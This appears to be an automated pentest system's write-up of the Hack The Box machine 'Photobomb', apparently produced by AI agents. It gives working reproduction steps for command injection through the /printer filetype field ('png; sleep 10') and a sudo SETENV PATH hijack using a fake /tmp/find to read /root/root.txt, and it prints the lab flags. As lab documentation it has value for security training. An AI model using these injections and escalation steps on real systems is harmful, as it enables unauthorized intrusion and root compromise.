# Photobomb (HTB machine 500)

- **Difficulty** 35 (Easy), Linux
- **Started** 2026-11-26T17:07:12Z, IP `10.129.228.60`
- **ArTeX task** 54
- **User flag** `b37c93d37d69c1633a6918c719ce2cf8` — accepted
- **Root flag** `ea8ec541c29caa9ab019c58b38c30323` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 57 blobs referencing `10.129.228.60`.
- ArTeX task `54`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — OS command injection in /printer filetype parameter (RCE as wizard) (finding #104, `command_injection`)
  - **high** — Sudo SETENV >=> /opt/cleanup.sh PATH hijack to root (finding #105, `privilege_escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.228.60 (HTTP 80/tcp, nginx/1.18.0 (Ubuntu) fronting the Sinatra "Photobomb" app; vhost photobomb.htb). (finding #104)
- Endpoint: POST /printer (form: photo, filetype, dimensions). (finding #104)
- Parameter: filetype (select normally limited to jpg/png). (finding #104)
- Auth: HTTP Basic — credentials <password omitted>:<redacted> are disclosed by GET /photobomb.js. (finding #104)
- Credential source: photobomb.js served from the same web root. (finding #104)
- Host: photobomb / 10.129.228.60 (HTB "Photobomb", Linux). (finding #105)
- Component: /opt/cleanup.sh (mode r-xr-xr-x, root:root, 340 bytes) + /opt/.bashrc (mode r--r--r--, root:root, 2500 bytes). (finding #105)
- Configuration: sudoers rule for wizard — (root) SETENV: NOPASSWD: /opt/cleanup.sh (global secure_path is present but is bypassable specifically because of the SETENV tag). (finding #105)
- Injection point: any directory preceding the system paths in the attacker-supplied PATH (used here: /tmp). (finding #105)
- Delivery vector in this engagement: the separate authenticated filetype command injection in POST /printer (reported as its own finding, command_injection, finding_id 104 / node 717) was used to obtain the wizard shell; that prerequisite is *not* part of this defect. (finding #105)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #104 (critical, `command_injection`) — OS command injection in /printer filetype parameter (RCE as wizard)**
- **Enumeration / affected scope:** (1) Asset: 10.129.228.60 (HTTP 80/tcp, nginx/1.18.0 (Ubuntu) fronting the Sinatra "Photobomb" app; vhost photobomb.htb). (2) Endpoint: POST /printer (form: photo, filetype, dimensions). (3) Parameter: filetype (select normally limited to jpg/png). (4) Auth: HTTP Basic — credentials <password omitted>:<redacted> are disclosed by GET /photobomb.js. (5) Credential source: photobomb.js served from the same web root.
- **Attack path:** The Photobomb web application (Sinatra app served by nginx on 10.129.228.60) builds a shell command from the POST /printer form field filetype without validation or quoting; a value such as png; sleep 10 is executed by the shell, giving arbitrary OS command execution as the web account wizard (uid 1000).
- **Key reproduction steps:** (1) Add the vhost (no DNS for HTB vhosts) or use a Host header: curl -H 'Host: photobomb.htb' (or --resolve photobomb.htb:80:10.129.228.60). (2) Obtain credentials from the public JavaScript: curl --noproxy '*' -s -H 'Host: photobomb.htb' http://10.129.228.60/photobomb.js → link http://<password omitted>:<redacted>@photobomb.htb/printer. (3) Confirm the form: curl --noproxy '*' -s -H 'Host: photobomb.htb' -u '<password omitted>:<redacted>' http://10.129.228.60/printer returns the print form (fields photo, filetype with options jpg/png, dimensions). (4) Confirm execution by timing: send filetype=jpg (fast, 200) and then filetype=png; sleep 10 (500, ~11 s). (5) Exfiltrate command output through the app's writable public/ directory, then fetch it with a plain GET (see PoC).
- **Outcome / measured impact:** Executed live against 10.129.228.60: Timing proof: baseline filetype=jpg → status=200 time=1.005885; injected filetype=png; sleep 10 → status=500 time=11.099049 (delta ≈ +10.09 s, matching the injected sleep). 1 of 1 injected payload executed (no payload was blocked). Command output proof: a single injected form submission ran 3 chained commands and wrote 3 files; reading them back over HTTP returned the 33-byte user flag <hex omitted>, id output uid=1000(wizard) gid=1000(wizard) groups=1000(wizard), the full sudo -n -l output, and a directory listing of /opt and /home/wizard. Reach: arbitrary command execution on the container filesystem as wizard; the same primitive was then used to write a hijacked find binary and run sudo ... /opt/cleanup.sh, producing root.txt (<hex omitted>) — i.e. the injection reached root through one local step.

**Finding #105 (high, `privilege_escalation`) — Sudo SETENV >=> /opt/cleanup.sh PATH hijack to root**
- **Enumeration / affected scope:** (1) Host: photobomb / 10.129.228.60 (HTB "Photobomb", Linux). (2) Component: /opt/cleanup.sh (mode r-xr-xr-x, root:root, 340 bytes) + /opt/.bashrc (mode r--r--r--, root:root, 2500 bytes). (3) Configuration: sudoers rule for wizard — (root) SETENV: NOPASSWD: /opt/cleanup.sh (global secure_path is present but is bypassable specifically because of the SETENV tag). (4) Injection point: any directory preceding the system paths in the attacker-supplied PATH (used here: /tmp). (5) Delivery vector in this engagement: the separate authenticated filetype command injection in POST /printer (reported as its own finding, command_injection, finding_id 104 / node 717) was used to obtain the wizard shell; that prerequisite is *not* part of this defect.
- **Attack path:** The local user wizard may run /opt/cleanup.sh as root via sudo with the SETENV tag ((root) SETENV: NOPASSWD: /opt/cleanup.sh). Because the script sources /opt/.bashrc (which only *strips* /snap/bin from PATH instead of resetting it) and then invokes find by bare name, an attacker can prepend a writable directory containing a fake find and have it executed as root.
- **Key reproduction steps:** (1) Confirm the sudo rule as wizard: Output includes: User wizard may run the following commands on photobomb: (root) SETENV: NOPASSWD: /opt/cleanup.sh (2) Read the script and note the unqualified find: #!/bin/bash find source_images -type f -name '*.jpg' -exec chown root:root {} \; (3) Read /opt/.bashrc and confirm it does not reset PATH (it only removes /snap/bin): PATH=${PATH/:\/snap\/bin/} Verified after sourcing: the effective PATH remained /usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin, i.e. caller-influenced. (4) Plant the fake find in a writable directory and run the script with an attacker-controlled PATH: printf '#!/bin/bash\ncat /root/root.txt > /home/wizard/photobomb/public/root.txt 2>&1\nchmod 644 /home/wizard/photobomb/public/root.txt\n' > /tmp/find chmod +x /tmp/find sudo PATH=/tmp:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin /opt/cleanup.sh (5) Verify the escalation:
- **Outcome / measured impact:** 1 of 1 attempted escalation paths succeeded (SETENV + PATH override on /opt/cleanup.sh), on the first payload, in 1.15 s wall time (status=500 time=1.152566; the HTTP 500 is the web layer's response for the command-injection delivery, not a failure of the escalation). 1 of 1 sudo rules for wizard is exploitable — sudo -n -l returned exactly one entry: (root) SETENV: NOPASSWD: /opt/cleanup.sh. Resulting root-owned artifact: -rw-r--r-- 1 root root 33 Nov 26 17:11 /home/wizard/photobomb/public/root.txt, whose contents are the 32-hex-character root flag <hex omitted> — i.e. an exact copy of /root/root.txt, created by the hijacked find running as root. Ownership root:root on a file written by the attacker-controlled script is the proof that the code path executed with UID 0. Evidence basis: executed live against 10.129.228.60 (Photobomb) as wizard; no simulation.

### Privilege escalation

- **Finding #105 (high) — Sudo SETENV >=> /opt/cleanup.sh PATH hijack to root:** The local user wizard may run /opt/cleanup.sh as root via sudo with the SETENV tag ((root) SETENV: NOPASSWD: /opt/cleanup.sh). Because the script sources /opt/.bashrc (which only *strips* /snap/bin from PATH instead of resetting it) and then invokes find by bare name, an attacker can prepend a writable directory containing a fake find and have it executed as root.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 500).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=54` has status `done`, completed `2026-11-26T17:13:33.038261+00:00`.
- Findings recorded for this task: 2 (finding IDs #104, #105).

### Source references

- Queue entry: `notes/queue.json` (id 500, slug `photobomb-500`, state `solved`, retired `true`).
- Task record: `data/tasks/54/` (4 files; task name `HTB Photobomb (10.129.228.60)`).
- Local ARTEX task DB findings: #104, #105.
- Captured transcripts: `data/transcripts/conv-105.jsonl`, `data/transcripts/conv-106.jsonl`, `data/transcripts/exp54-planner.jsonl`, `data/transcripts/exp54-worker-i713.jsonl`, `data/transcripts/exp54-worker-i719.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 57 blobs referencing `10.129.228.60`.
- Historical ARTEX run log: `.work/logs/box-500.log` (main checkout).
